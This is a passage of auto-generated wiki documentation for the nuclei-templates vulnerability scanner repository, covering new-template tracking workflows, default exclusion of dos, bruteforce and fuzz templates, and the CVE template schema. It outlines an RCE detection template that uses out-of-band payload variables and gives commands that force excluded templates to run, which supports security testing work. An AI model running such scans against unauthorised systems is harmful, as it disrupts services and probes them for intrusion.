    GET_TAG --> DIFF
    DIFF --> FILTER
    FILTER --> OUTPUT
    OUTPUT --> COMMIT
    COMMIT --> PUSH
    
    class OUTPUT fill:#f9f9f9
```

**Workflow Definition** ([.github/workflows/new-templates.yml:1-36]()):

**Trigger Conditions**:
- Push to `main` branch with `.yaml` file changes ([.github/workflows/new-templates.yml:4-8]())
- Manual workflow dispatch ([.github/workflows/new-templates.yml:9]())
- Published release ([.github/workflows/new-templates.yml:10-11]())

**Generation Logic** ([.github/workflows/new-templates.yml:26-27]()):
```bash
LATEST_TAG=$(git describe --tags `git rev-list --tags --max-count=1`)
git diff --name-only --diff-filter=A $LATEST_TAG @ . | grep -v "^\.github/" | grep "\.yaml$" | tee .new-additions
```

**Command Breakdown**:

| Component | Purpose |
|-----------|---------|
| `git describe --tags ...` | Find most recent tag |
| `git diff --name-only` | List changed file names |
| `--diff-filter=A` | Only include added files (not modified/deleted) |
| `$LATEST_TAG @ .` | Compare tag to current HEAD |
| `grep -v "^\.github/"` | Exclude GitHub workflow files |
| `grep "\.yaml$"` | Only include YAML files |
| `tee .new-additions` | Write to file and stdout |

**Output Format** ([.new-additions:1-64]()):
```
code/cves/2026/CVE-2026-10795.yaml
code/cves/2026/CVE-2026-31431.yaml
http/cves/2020/CVE-2020-36884.yaml
http/cves/2021/CVE-2021-3239.yaml
http/cves/2022/CVE-2022-44727.yaml
```

The file contains absolute paths from repository root, one per line.

**Sources**: [.github/workflows/new-templates.yml](), [.new-additions]()

## Integration with Template Lifecycle

The checksum, validation, and signing systems integrate into the complete template lifecycle:

### Template Lifecycle Integration Flow

```mermaid
graph TB
    PR["Pull Request Created"]
    
    subgraph "Validation Phase"
        LINT["YAML Lint"]
        VALIDATE["Nuclei Validate"]
        WEAK["Weak Matcher Check"]
    end
    
    MERGE["Merge to main"]
    
    subgraph "Post-Merge Phase"
        CHECKSUM["Generate Checksums<br/>(templates-checksum.txt)"]
        NEWLIST["Update New Additions<br/>(.new-additions)"]
        SIGN_LINUX["Sign Templates (Linux)"]
        SIGN_WIN["Sign Templates (Windows)"]
        STATS["Generate Statistics"]
    end
    
    PUBLISH["Templates Available"]
    
    PR --> LINT
    PR --> VALIDATE
    PR --> WEAK
    LINT --> MERGE
    VALIDATE --> MERGE
    WEAK --> MERGE
    
    MERGE --> CHECKSUM
    MERGE --> NEWLIST
    MERGE --> SIGN_LINUX
    SIGN_LINUX --> SIGN_WIN
    SIGN_WIN --> STATS
    
    CHECKSUM --> PUBLISH
    NEWLIST --> PUBLISH
    STATS --> PUBLISH
    
    class CHECKSUM fill:#f9f9f9
    class NEWLIST fill:#f9f9f9
```

**Execution Order**:

1. **Pre-Merge** (parallel):
   - YAML linting validates syntax
   - Nuclei validation checks logic
   - Weak matcher testing prevents false positives

2. **Post-Merge** (sequential):
   - Checksum generation ([.github/workflows/template-checksum.yml]())
   - New additions tracking ([.github/workflows/new-templates.yml]())
   - Linux signing ([.github/workflows/template-sign.yml]())
   - Windows re-signing ([.github/workflows/template-sign.yml]())
   - Statistics generation (see [Contributing to Nuclei Templates](#7))

Each phase produces artifacts committed back to the repository, creating an audit trail of template modifications.

**Sources**: [.github/workflows/template-checksum.yml](), [.github/workflows/new-templates.yml](), [.github/workflows/template-sign.yml](), [.github/workflows/tests.yml]()

## Quality Assurance Summary

The combined checksum, validation, and signing systems provide multi-layered quality assurance:

| Layer | System | Protection |
|-------|--------|------------|
| **Syntactic** | YAML Linting | Prevents malformed templates |
| **Semantic** | Nuclei Validation | Ensures logical correctness |
| **Behavioral** | Weak Matcher Testing | Prevents false positives |
| **Integrity** | Checksum System | Detects unauthorized modifications |
| **Authenticity** | Template Signing | Verifies template origin |
| **Traceability** | New Additions Tracking | Identifies recent changes |

This defense-in-depth approach ensures that only valid, tested, and authenticated templates reach end users, maintaining the security and reliability of the nuclei-templates ecosystem.

**Sources**: [.github/workflows/tests.yml](), [.github/workflows/template-checksum.yml](), [.github/workflows/template-sign.yml](), [.github/workflows/new-templates.yml]()

---

# Page: Template Exclusion Rules

# Template Exclusion Rules

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/scripts/README.tmpl](.github/scripts/README.tmpl)
- [.github/scripts/README_CN.tmpl](.github/scripts/README_CN.tmpl)
- [.github/scripts/README_JA.tmpl](.github/scripts/README_JA.tmpl)
- [.github/scripts/README_KR.tmpl](.github/scripts/README_KR.tmpl)
- [.github/scripts/count-kev-stats.py](.github/scripts/count-kev-stats.py)
- [.github/scripts/update-readme.py](.github/scripts/update-readme.py)
- [.nuclei-ignore](.nuclei-ignore)
- [PULL_REQUEST_TEMPLATE.md](PULL_REQUEST_TEMPLATE.md)
- [README.md](README.md)
- [README_CN.md](README_CN.md)
- [README_JA.md](README_JA.md)
- [README_KR.md](README_KR.md)
- [http/credential-stuffing/README.md](http/credential-stuffing/README.md)
- [http/cves/2014/CVE-2014-9608.yaml](http/cves/2014/CVE-2014-9608.yaml)

</details>



## Purpose and Scope

This document describes the template exclusion system in the nuclei-templates repository. The exclusion system controls which templates are skipped during default Nuclei scans based on tags or specific file paths. This mechanism prevents potentially disruptive templates (denial-of-service, brute-force attacks) and templates with weak matchers from executing unless explicitly requested by users.

For information about template validation and quality control, see [Template Checksums and Validation](#2.2). For details on how templates are organized by tags and severity, see [Template Structure and Organization](#2.1).

**Sources:** [.nuclei-ignore:1-40]()

---

## Exclusion System Architecture

The template exclusion system operates as a filter between the template collection and the Nuclei scanning engine. Templates marked for exclusion remain in the repository but are skipped during default scan operations unless the user explicitly overrides the exclusion.

### System Overview

```mermaid
graph TB
    REPO["nuclei-templates Repository<br/>11,997 files"]
    IGNORE[".nuclei-ignore File<br/>Auto-managed exclusion rules"]
    USER["User Config<br/>$HOME/.config/nuclei/config.yaml"]
    ENGINE["Nuclei Scanner Engine"]
    
    REPO -->|"reads exclusions"| IGNORE
    IGNORE -->|"default exclusions"| ENGINE
    USER -->|"user overrides"| ENGINE
    
    subgraph "Excluded by Tags"
        TAG_DOS["dos tag"]
        TAG_LOCAL["local tag"]
        TAG_FUZZ["fuzz tag"]
        TAG_BF["bruteforce tag"]
        TAG_TXT["txt-service tag"]
    end
    
    subgraph "Excluded by File Path"
        FILE1["http/cves/2019/CVE-2019-14696.yaml<br/>Weak matcher"]
        FILE2["http/cves/2021/CVE-2021-28164.yaml<br/>Weak matcher"]
        FILE3["http/fuzzing/wordpress-themes-detect.yaml<br/>Fuzzing template"]
        FILE4["dns/soa-detect.yaml<br/>DNS enumeration"]
    end
    
    IGNORE -->|"excludes"| TAG_DOS
    IGNORE -->|"excludes"| TAG_LOCAL
    IGNORE -->|"excludes"| TAG_FUZZ
    IGNORE -->|"excludes"| TAG_BF
    IGNORE -->|"excludes"| TAG_TXT
    
    IGNORE -->|"excludes"| FILE1
    IGNORE -->|"excludes"| FILE2
    IGNORE -->|"excludes"| FILE3
    IGNORE -->|"excludes"| FILE4
    
    TAG_DOS -.->|"skipped unless -t dos"| ENGINE
    FILE1 -.->|"skipped unless -t path"| ENGINE
```

**Sources:** [.nuclei-ignore:1-40](), [README.md:70]()

---

## The .nuclei-ignore File

The `.nuclei-ignore` file is the central configuration file for template exclusions. It resides in the repository root and uses YAML syntax to define two types of exclusions: tag-based and file-based.

### File Structure

| Section | Purpose | Update Method |
|---------|---------|---------------|
| Header Comments | Documentation and warnings | Manual |
| `tags:` | List of tag identifiers to exclude | Auto-managed by Nuclei |
| `files:` | List of template file paths to exclude | Auto-managed by Nuclei |

### Auto-Management Warning

The file includes explicit warnings that it should not be manually edited:

```
# ============ DO NOT EDIT ============
# Automatically updated by nuclei on execution from nuclei-templates
# User changes should be in nuclei config file
# ============ DO NOT EDIT ============
```

This warning appears at [.nuclei-ignore:7-10]() and indicates that the file is synchronized from the nuclei-templates repository to the user's local Nuclei installation during template updates. Any manual changes would be overwritten.

**Sources:** [.nuclei-ignore:1-10]()

---

## Tag-Based Exclusion

Tag-based exclusion filters out all templates that contain specific tags in their metadata. Tags are defined in each template's `tags` field and represent categories of functionality or risk.

### Default Excluded Tags

The following tags are excluded by default:

```yaml
tags:
  - "dos"
  - "local"
  - "fuzz"
  - "bruteforce"
  - "txt-service"
```

**Sources:** [.nuclei-ignore:15-20]()

### Tag Exclusion Mechanism

```mermaid
graph LR
    TEMPLATE["Template YAML<br/>CVE-2014-9608.yaml"]
    TAGS["tags field<br/>cve2014, cve, netsweeper, xss, packetstorm"]
    IGNORE_TAGS["Excluded Tags List<br/>dos, local, fuzz, bruteforce, txt-service"]
    MATCH["Tag Matcher"]
    EXECUTE["Execute Template"]
    SKIP["Skip Template"]
    
    TEMPLATE -->|"contains"| TAGS
    TAGS --> MATCH
    IGNORE_TAGS --> MATCH
    MATCH -->|"no match"| EXECUTE
    MATCH -->|"match found"| SKIP
```

For example, a template with the following structure would NOT be excluded because none of its tags match the exclusion list:

```yaml
tags: cve2014,cve,netsweeper,xss,packetstorm
```

However, a template with `tags: dos,cve2021` WOULD be excluded due to the presence of the `dos` tag.

**Sources:** [.nuclei-ignore:15-20](), [http/cves/2014/CVE-2014-9608.yaml:30]()

### Rationale for Tag-Based Exclusions

| Tag | Reason for Exclusion | Risk Type |
|-----|---------------------|-----------|
| `dos` | Can cause service disruption on target systems | Operational impact |
| `local` | Requires local file system access, not applicable to remote scanning | Execution context mismatch |
| `fuzz` | High-volume requests may trigger rate limiting or IDS alerts | Detection risk |
| `bruteforce` | Generates many authentication attempts, may lock accounts | Account security |
| `txt-service` | Enumeration templates that may be too noisy for default scans | Detection risk |

**Sources:** [.nuclei-ignore:12-20]()

---

## File-Based Exclusion

File-based exclusion targets specific template files by their relative path within the repository. This is primarily used for templates with weak matchers that may generate false positives.

### Excluded Template Files

The current exclusion list contains 10 file paths (with one duplicate):

```yaml
files:
  - http/cves/2019/CVE-2019-14696.yaml
  - http/cves/2021/CVE-2021-28164.yaml
  - http/fuzzing/wordpress-themes-detect.yaml
  - http/fuzzing/mdb-database-file.yaml
  - http/fuzzing/iis-shortname.yaml
  - dns/soa-detect.yaml
  - javascript/enumeration/pop3/pop3-capabilities-enum.yaml
  - javascript/enumeration/redis/redis-require-auth.yaml
  - dast/vulnerabilities/sqli/time-based-sqli.yaml
  - javascript/enumeration/minecraft-enum.yaml
  - javascript/enumeration/minecraft-enum.yaml  # Duplicate entry
```

**Sources:** [.nuclei-ignore:28-40]()

### Weak Matcher Exclusions

Templates in the `files:` section are explicitly documented as having "weak matchers" that may generate false positive results:

```
# The following templates have been excluded because they have weak matchers and may generate FP results.
# Please feel free to create PR if you can update the templates with strict matchers.
```

This comment at [.nuclei-ignore:22-23]() indicates that these exclusions are temporary and welcomes community contributions to improve the matchers, allowing the templates to be re-enabled.

### File Exclusion Categories

| Category | Example Files | Reason |
|----------|--------------|--------|
| CVE Templates | `CVE-2019-14696.yaml`, `CVE-2021-28164.yaml` | Weak matchers causing false positives |
| Fuzzing Templates | `wordpress-themes-detect.yaml`, `mdb-database-file.yaml`, `iis-shortname.yaml` | High false positive rate |
| DNS Enumeration | `soa-detect.yaml` | Too generic |
| Service Enumeration | `pop3-capabilities-enum.yaml`, `redis-require-auth.yaml`, `minecraft-enum.yaml` | Overly broad detection |
| DAST Vulnerabilities | `time-based-sqli.yaml` | Time-based detection unreliable |

**Sources:** [.nuclei-ignore:22-40]()

---

## Auto-Management vs User Configuration

The `.nuclei-ignore` file operates as a read-only reference that is synchronized from the nuclei-templates repository. User customizations must be made in a separate configuration location.

### Configuration Hierarchy

```mermaid
graph TB
    UPSTREAM["nuclei-templates/.nuclei-ignore<br/>Repository default exclusions"]
    LOCAL["$HOME/.config/nuclei/.nuclei-ignore<br/>Local copy (auto-synced)"]
    USER["$HOME/.config/nuclei/config.yaml<br/>User custom exclusions"]
    EFFECTIVE["Effective Exclusion List<br/>Used by Nuclei Engine"]
    
    UPSTREAM -->|"git pull / template update"| LOCAL
    LOCAL -->|"default exclusions"| EFFECTIVE
    USER -->|"user additions/overrides"| EFFECTIVE
    
    UPSTREAM -.->|"DO NOT EDIT warning"| LOCAL
```

### User Configuration Options

Users can customize exclusions in their Nuclei configuration file (`$HOME/.config/nuclei/config.yaml`) with the following options:

| Configuration | Effect | Example |
|--------------|--------|---------|
| Additional tag exclusions | Adds to default excluded tags | `exclude-tags: ["intrusive", "experimental"]` |
| Additional file exclusions | Adds to default excluded files | `exclude-templates: ["custom/template.yaml"]` |
| Override with inclusion | Forces execution of excluded templates | `nuclei -t dos` (includes dos-tagged templates) |
| Include specific files | Runs specific excluded templates | `nuclei -t http/cves/2019/CVE-2019-14696.yaml` |

### Update Mechanism

The `.nuclei-ignore` file is updated through the template update process:

1. User runs `nuclei -update-templates`
2. Nuclei pulls latest nuclei-templates from GitHub
3. `.nuclei-ignore` is copied to local Nuclei configuration directory
4. Previous local `.nuclei-ignore` is overwritten
5. User's `config.yaml` exclusions remain intact

**Sources:** [.nuclei-ignore:7-10]()

---

## Integration with Nuclei Scanner

The exclusion system integrates with the Nuclei scanner engine during template loading and execution phases.

### Template Loading Flow

```mermaid
graph TB
    START["nuclei -u https://target.com"]
    LOAD["Load All Templates<br/>from templates directory"]
    READ_IGNORE["Read .nuclei-ignore file"]
    READ_CONFIG["Read config.yaml"]
    
    FILTER_TAGS["Filter templates by<br/>excluded tags"]
    FILTER_FILES["Filter templates by<br/>excluded files"]
    
    USER_OVERRIDE{"User specified<br/>-t or -tags flag?"}
    
    APPLY_FILTER["Apply Exclusion Filters"]
    SKIP_FILTER["Skip Exclusion Filters<br/>Include specified templates"]
    
    EXECUTE["Execute Template Set"]
    
    START --> LOAD
    LOAD --> READ_IGNORE
    READ_IGNORE --> READ_CONFIG
    READ_CONFIG --> USER_OVERRIDE
    
    USER_OVERRIDE -->|"No"| APPLY_FILTER
    USER_OVERRIDE -->|"Yes"| SKIP_FILTER
    
    APPLY_FILTER --> FILTER_TAGS
    FILTER_TAGS --> FILTER_FILES
    FILTER_FILES --> EXECUTE
    
    SKIP_FILTER --> EXECUTE
```

### Command-Line Override Examples

| Command | Effect | Excluded Templates Behavior |
|---------|--------|---------------------------|
| `nuclei -u target.com` | Default scan | All excluded tags and files skipped |
| `nuclei -u target.com -t dos` | Include dos templates | Only dos-tagged templates run (others excluded) |
| `nuclei -u target.com -tags cve,dos` | Include multiple tags | CVE and dos templates run |
| `nuclei -u target.com -t http/fuzzing/` | Include fuzzing directory | All fuzzing templates run, including excluded ones |
| `nuclei -u target.com -t CVE-2019-14696.yaml` | Include specific excluded file | That specific template runs |

### Exclusion Precedence Rules

1. **Explicit inclusion overrides all exclusions**: If a template is specified via `-t` or `-tags`, it will execute even if listed in `.nuclei-ignore`
2. **File exclusions take precedence over tags**: A template excluded by file path won't run even if its tags are not excluded
3. **User config additions merge with defaults**: Custom exclusions in `config.yaml` are additive, not replacements

**Sources:** [.nuclei-ignore:1-40]()

---

## Relationship to Template Validation

The exclusion system complements but differs from the template validation system described in [Template Checksums and Validation](#2.2). The distinction is:

| System | Purpose | Scope | Timing |
|--------|---------|-------|--------|
| Exclusion Rules | Prevent execution of risky or low-quality templates during scans | Runtime filtering | Scan execution time |
| Validation System | Ensure template syntax, logic, and matcher quality before merge | Development-time quality control | PR merge time |

Templates in the exclusion list are syntactically valid and have passed validation, but are excluded for operational reasons (disruption risk, false positives, excessive noise).

### Weak Matcher Migration Path

Templates excluded due to weak matchers can be improved and removed from exclusions:

1. Contributor improves template matchers to reduce false positives
2. Template passes the three-stage validation pipeline (see [Template Checksums and Validation](#2.2))
3. Maintainers verify improved matcher quality
4. Template is removed from `.nuclei-ignore` files section
5. Template becomes available in default scans

The comment at [.nuclei-ignore:22-23]() explicitly invites such improvements: "Please feel free to create PR if you can update the templates with strict matchers."

**Sources:** [.nuclei-ignore:22-23](), [.nuclei-ignore:28-40]()

---

# Page: Vulnerability Database System

# Vulnerability Database System

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.new-additions](.new-additions)
- [cves.json](cves.json)
- [cves.json-checksum.txt](cves.json-checksum.txt)
- [helpers/wordlists/wordpress-plugins.txt](helpers/wordlists/wordpress-plugins.txt)
- [helpers/wordlists/wordpress-themes.txt](helpers/wordlists/wordpress-themes.txt)
- [http/cves/2020/CVE-2020-13700.yaml](http/cves/2020/CVE-2020-13700.yaml)
- [http/cves/2020/CVE-2020-13851.yaml](http/cves/2020/CVE-2020-13851.yaml)
- [http/cves/2020/CVE-2020-8497.yaml](http/cves/2020/CVE-2020-8497.yaml)
- [http/cves/2021/CVE-2021-24915.yaml](http/cves/2021/CVE-2021-24915.yaml)
- [http/cves/2022/CVE-2022-0785.yaml](http/cves/2022/CVE-2022-0785.yaml)
- [http/cves/2023/CVE-2023-38992.yaml](http/cves/2023/CVE-2023-38992.yaml)
- [http/cves/2024/CVE-2024-10152.yaml](http/cves/2024/CVE-2024-10152.yaml)
- [http/cves/2024/CVE-2024-23167.yaml](http/cves/2024/CVE-2024-23167.yaml)
- [http/cves/2024/CVE-2024-3605.yaml](http/cves/2024/CVE-2024-3605.yaml)
- [http/cves/2024/CVE-2024-41667.yaml](http/cves/2024/CVE-2024-41667.yaml)
- [http/cves/2025/CVE-2025-10353.yaml](http/cves/2025/CVE-2025-10353.yaml)
- [http/cves/2025/CVE-2025-1338.yaml](http/cves/2025/CVE-2025-1338.yaml)
- [http/cves/2025/CVE-2025-15503.yaml](http/cves/2025/CVE-2025-15503.yaml)
- [http/cves/2025/CVE-2025-22214.yaml](http/cves/2025/CVE-2025-22214.yaml)
- [http/cves/2025/CVE-2025-24963.yaml](http/cves/2025/CVE-2025-24963.yaml)
- [http/cves/2025/CVE-2025-27817.yaml](http/cves/2025/CVE-2025-27817.yaml)
- [http/cves/2025/CVE-2025-4078.yaml](http/cves/2025/CVE-2025-4078.yaml)
- [http/cves/2025/CVE-2025-53558.yaml](http/cves/2025/CVE-2025-53558.yaml)
- [http/cves/2025/CVE-2025-56132.yaml](http/cves/2025/CVE-2025-56132.yaml)
- [http/cves/2025/CVE-2025-58044.yaml](http/cves/2025/CVE-2025-58044.yaml)
- [http/cves/2025/CVE-2025-58179.yaml](http/cves/2025/CVE-2025-58179.yaml)
- [http/cves/2025/CVE-2025-62512.yaml](http/cves/2025/CVE-2025-62512.yaml)
- [http/cves/2025/CVE-2025-68043.yaml](http/cves/2025/CVE-2025-68043.yaml)
- [http/cves/2025/CVE-2025-68613.yaml](http/cves/2025/CVE-2025-68613.yaml)
- [http/cves/2025/CVE-2025-71243.yaml](http/cves/2025/CVE-2025-71243.yaml)
- [http/cves/2025/CVE-2025-8266.yaml](http/cves/2025/CVE-2025-8266.yaml)
- [http/cves/2026/CVE-2026-1207.yaml](http/cves/2026/CVE-2026-1207.yaml)
- [http/cves/2026/CVE-2026-2025.yaml](http/cves/2026/CVE-2026-2025.yaml)
- [http/cves/2026/CVE-2026-21445.yaml](http/cves/2026/CVE-2026-21445.yaml)
- [http/cves/2026/CVE-2026-33478.yaml](http/cves/2026/CVE-2026-33478.yaml)
- [http/cves/2026/CVE-2026-3844.yaml](http/cves/2026/CVE-2026-3844.yaml)
- [http/exposed-panels/arcane-login-panel.yaml](http/exposed-panels/arcane-login-panel.yaml)
- [http/misconfiguration/installer/mistserver-installer.yaml](http/misconfiguration/installer/mistserver-installer.yaml)
- [http/technologies/wordpress/plugins/advanced-custom-fields.yaml](http/technologies/wordpress/plugins/advanced-custom-fields.yaml)
- [http/technologies/wordpress/plugins/burst-statistics.yaml](http/technologies/wordpress/plugins/burst-statistics.yaml)
- [http/vulnerabilities/other/fumengyun-sqli.yaml](http/vulnerabilities/other/fumengyun-sqli.yaml)
- [javascript/enumeration/minecraft-enum.yaml](javascript/enumeration/minecraft-enum.yaml)
- [network/detection/esmtp-detect.yaml](network/detection/esmtp-detect.yaml)
- [network/detection/exim-detect.yaml](network/detection/exim-detect.yaml)
- [network/detection/imap-detect.yaml](network/detection/imap-detect.yaml)
- [network/detection/totemomail-smtp-detect.yaml](network/detection/totemomail-smtp-detect.yaml)
- [templates-checksum.txt](templates-checksum.txt)

</details>



## Purpose and Scope

The Vulnerability Database System manages 3,478 CVE (Common Vulnerabilities and Exposures) templates within the nuclei-templates repository. These templates enable automated detection of known security vulnerabilities across web applications, network services, cloud infrastructure, and enterprise software. The system provides structured metadata, version tracking, and categorization for vulnerability templates organized chronologically from 2000 to 2026.

This document covers the overall vulnerability database architecture, template organization, metadata management, and validation systems. For detailed information about specific vulnerability categories, see:
- CVE metadata schema and year-based organization: [CVE Database Structure](#3.1)
- Web application vulnerabilities (Log4j, SQLi, XSS): [HTTP/Web Application Vulnerabilities](#3.2)
- Admin panel exposure and misconfigurations: [Exposed Panels and Misconfigurations](#3.3)
- WordPress, Joomla, and other CMS exploits: [CMS-Specific Vulnerabilities](#3.4)
- Network protocols and certificate issues: [Network Protocol and SSL/TLS Vulnerabilities](#3.5)

## System Architecture Overview

The vulnerability database consists of YAML-formatted detection templates organized by year, a centralized JSON metadata file, and validation infrastructure that ensures template integrity.

```mermaid
graph TB
    subgraph "Template Storage"
        HTTP_CVES["http/cves/<br/>3,478 CVE Templates"]
        CVE_2000["2000/<br/>Historical CVEs"]
        CVE_2023["2023/<br/>718 templates"]
        CVE_2024["2024/<br/>Latest templates"]
        CVE_2025["2025/<br/>Current year"]
        CVE_2026["2026/<br/>Future CVEs"]
        
        HTTP_CVES --> CVE_2000
        HTTP_CVES --> CVE_2023
        HTTP_CVES --> CVE_2024
        HTTP_CVES --> CVE_2025
        HTTP_CVES --> CVE_2026
    end
    
    subgraph "Metadata Management"
        CVES_JSON["cves.json<br/>Aggregated Metadata"]
        CHECKSUM["cves.json-checksum.txt<br/>MD5: 37ae95012d9c"]
        NEW_ADDS[".new-additions<br/>Recent CVE Additions"]
        
        CVES_JSON --> CHECKSUM
    end
    
    subgraph "Template Structure"
        YAML_TEMPLATE["CVE-YYYY-XXXXX.yaml"]
        INFO_SECTION["info:<br/>Name, Severity, Description"]
        CLASS_SECTION["classification:<br/>CVSS, EPSS, CWE, CPE"]
        HTTP_SECTION["http:<br/>Detection Logic"]
        
        YAML_TEMPLATE --> INFO_SECTION
        YAML_TEMPLATE --> CLASS_SECTION
        YAML_TEMPLATE --> HTTP_SECTION
    end
    
    subgraph "Automation Pipeline"
        CVE_WORKFLOW["cve2json.yml<br/>GitHub Actions"]
        TEMPLATE_SIGN["template-sign.yml<br/>Cryptographic Signing"]
    end
    
    HTTP_CVES --> NEW_ADDS
    HTTP_CVES --> CVE_WORKFLOW
    CVE_WORKFLOW --> CVES_JSON
    YAML_TEMPLATE -.example.-> CVE_2024
    TEMPLATE_SIGN --> HTTP_CVES
    
    style HTTP_CVES fill:#f9f9f9,stroke:#333,stroke-width:2px
    style CVES_JSON fill:#f9f9f9,stroke:#333,stroke-width:2px
```

**Sources:** [cves.json:1-50](), [.new-additions:1-64](), [templates-checksum.txt:1-10](), [http/cves/2020/CVE-2020-13700.yaml:1-55]()

## CVE Template File Organization

CVE templates are stored in year-based subdirectories under `http/cves/` with a standardized naming convention `CVE-YYYY-NNNNN.yaml`. This hierarchical organization enables efficient template discovery and chronological tracking of vulnerability disclosures.

```mermaid
graph LR
    ROOT["http/cves/"]
    
    ROOT --> Y2000["2000/"]
    ROOT --> Y2010["2010/"]
    ROOT --> Y2020["2020/"]
    ROOT --> Y2023["2023/"]
    ROOT --> Y2024["2024/"]
    ROOT --> Y2025["2025/"]
    ROOT --> Y2026["2026/"]
    
    Y2000 --> T2000["CVE-2000-0114.yaml<br/>CVE-2000-0760.yaml"]
    Y2010 --> T2010["CVE-2010-0219.yaml<br/>CVE-2010-2018.yaml"]
    Y2020 --> T2020["CVE-2020-13700.yaml<br/>CVE-2020-29279.yaml<br/>CVE-2020-4427.yaml"]
    Y2023 --> T2023["CVE-2023-30194.yaml<br/>CVE-2023-34133.yaml"]
    Y2024 --> T2024["CVE-2024-10708.yaml<br/>CVE-2024-35286.yaml<br/>CVE-2024-42009.yaml<br/>CVE-2024-9166.yaml"]
    Y2025 --> T2025["CVE-2025-25034.yaml<br/>CVE-2025-58751.yaml<br/>CVE-2025-59049.yaml<br/>CVE-2025-61666.yaml<br/>CVE-2025-9196.yaml"]
    Y2026 --> T2026["CVE-2026-10520.yaml<br/>CVE-2026-25527.yaml<br/>CVE-2026-3844.yaml"]
    
    style ROOT fill:#f9f9f9,stroke:#333,stroke-width:2px
```

**Recent Additions Tracking**

The `.new-additions` file maintains a chronological log of newly added CVE templates, serving as a change feed for template updates:

| File Path | Purpose |
|-----------|---------|
| `.new-additions` | Lists recently added CVE templates in chronological order |
| Entry Format | `http/cves/YYYY/CVE-YYYY-NNNNN.yaml` |
| Update Frequency | Modified on every template merge via GitHub Actions |

**Sources:** [.new-additions:1-64](), [templates-checksum.txt:1-100]()

## CVE Template Structure

Each CVE template follows a standardized YAML schema with identification metadata, vulnerability classification, and detection logic. The structure enables both automated scanning and human-readable documentation.

### Standard Template Schema

```mermaid
graph TB
    TEMPLATE["CVE-YYYY-NNNNN.yaml"]
    
    subgraph "Identification Block"
        ID["id: CVE-YYYY-NNNNN"]
        INFO["info:"]
        NAME["name: Vulnerability Title"]
        AUTHOR["author: contributor"]
        SEVERITY["severity: critical|high|medium|low|info"]
        DESC["description: Detailed explanation"]
        IMPACT["impact: Attack consequences"]
        REMEDIATION["remediation: Fix guidance"]
        REFERENCE["reference: [URLs]"]
    end
    
    subgraph "Classification Block"
        CLASS["classification:"]
        CVSS_METRICS["cvss-metrics: CVSS:3.1/AV:N/..."]
        CVSS_SCORE["cvss-score: 7.5"]
        CVE_ID["cve-id: CVE-YYYY-NNNNN"]
        CWE_ID["cwe-id: CWE-639"]
        EPSS_SCORE["epss-score: 0.90784"]
        EPSS_PERCENTILE["epss-percentile: 0.99604"]
        CPE["cpe: cpe:2.3:a:vendor:product:*"]
    end
    
    subgraph "Metadata Block"
        META["metadata:"]
        MAX_REQ["max-request: 1"]
        VENDOR["vendor: product_vendor"]
        PRODUCT["product: product_name"]
        FRAMEWORK["framework: wordpress"]
    end
    
    subgraph "Detection Logic"
        TAGS["tags: cve,cve2020,wordpress,plugin"]
        HTTP["http:"]
        METHOD["method: GET"]
        PATH["path: [target endpoints]"]
        MATCHERS["matchers: Detection conditions"]
    end
    
    TEMPLATE --> ID
    TEMPLATE --> INFO
    TEMPLATE --> CLASS
    TEMPLATE --> META
    TEMPLATE --> TAGS
    TEMPLATE --> HTTP
    
    INFO --> NAME
    INFO --> AUTHOR
    INFO --> SEVERITY
    INFO --> DESC
    INFO --> IMPACT
    INFO --> REMEDIATION
    INFO --> REFERENCE
    
    CLASS --> CVSS_METRICS
    CLASS --> CVSS_SCORE
    CLASS --> CVE_ID
    CLASS --> CWE_ID
    CLASS --> EPSS_SCORE
    CLASS --> EPSS_PERCENTILE
    CLASS --> CPE
    
    META --> MAX_REQ
    META --> VENDOR
    META --> PRODUCT
    META --> FRAMEWORK
    
    HTTP --> METHOD
    HTTP --> PATH
    HTTP --> MATCHERS
    
    style TEMPLATE fill:#f9f9f9,stroke:#333,stroke-width:2px
```

### Example: CVE-2025-71243 Template Breakdown

The SPIP Saisies RCE vulnerability demonstrates a complete template structure, including OAST interaction for out-of-band detection:

| Section | Content | Purpose |
|---------|---------|---------|
| `id` | `CVE-2025-71243` | Unique template identifier |
| `info.name` | "SPIP Saisies - Remote Code Execution" | Human-readable title |
| `info.severity` | `critical` | Risk level classification |
| `classification.cvss-score` | `9.8` | Standardized severity metric |
| `classification.epss-score` | `0.05126` | Exploit prediction score (5.126% probability) |
| `classification.cwe-id` | `CWE-94` | Common Weakness Enumeration identifier |
| `variables` | `rce_payload`, `oob_payload`, `oob_curl` | Dynamic payloads for RCE and OAST |
| `flow` | `http(1) && (http(2) || http(3) || http(4))` | Defines execution order and conditions |
| `http.path` | `/spip.php?page=contact&_anciennes_valeurs={{url_encode(oob_payload)}}` | Detection endpoint with OAST payload |
| `matchers` | `contains(interactsh_protocol, "dns")` | Confirms OAST interaction |

**Sources:** [http/cves/2025/CVE-2025-71243.yaml:1-86]()

## CVE Metadata Aggregation System

The `cves.json` file aggregates metadata from all CVE templates into a single JSON structure for efficient querying, API consumption, and dashboard integration. This file is automatically regenerated by the `cve2json.yml` GitHub Actions workflow.

### JSON Metadata Schema

```mermaid
graph LR
    CVES_JSON["cves.json<br/>3,478 entries"]
    
    subgraph "Entry Structure"
        ID_FIELD["ID: CVE-YYYY-NNNNN"]
        INFO_FIELD["Info:"]
        NAME_FIELD["Name: Vulnerability title"]
        SEVERITY_FIELD["Severity: critical/high/medium/low"]
        DESC_FIELD["Description: Text"]
        CLASS_FIELD["Classification:"]
        CVSS_FIELD["CVSSScore: 7.5"]
        FILE_FIELD["file_path: http/cves/YYYY/..."]
    end
    
    CVES_JSON --> ID_FIELD
    INFO_FIELD --> NAME_FIELD
    INFO_FIELD --> SEVERITY_FIELD
    INFO_FIELD --> DESC_FIELD
    INFO_FIELD --> CLASS_FIELD
    CLASS_FIELD --> CVSS_FIELD
    CVES_JSON --> FILE_FIELD
    
    CHECKSUM_FILE["cves.json-checksum.txt<br/>MD5: 37ae95012d9c"]
    CVES_JSON --> CHECKSUM_FILE
    
    style CVES_JSON fill:#f9f9f9,stroke:#333,stroke-width:2px
```

### Sample Metadata Entries

The first five entries in `cves.json` demonstrate the standardized format:

```json
{
  "ID": "CVE-2000-0114",
  "Info": {
    "Name": "Microsoft FrontPage Extensions - Information Disclosure",
    "Severity": "medium",
    "Description": "Frontpage Server Extensions allows remote attackers...",
    "Classification": {
      "CVSSScore": "5.3"
    }
  },
  "file_path": "http/cves/2000/CVE-2000-0114.yaml"
}
```

### Integrity Verification

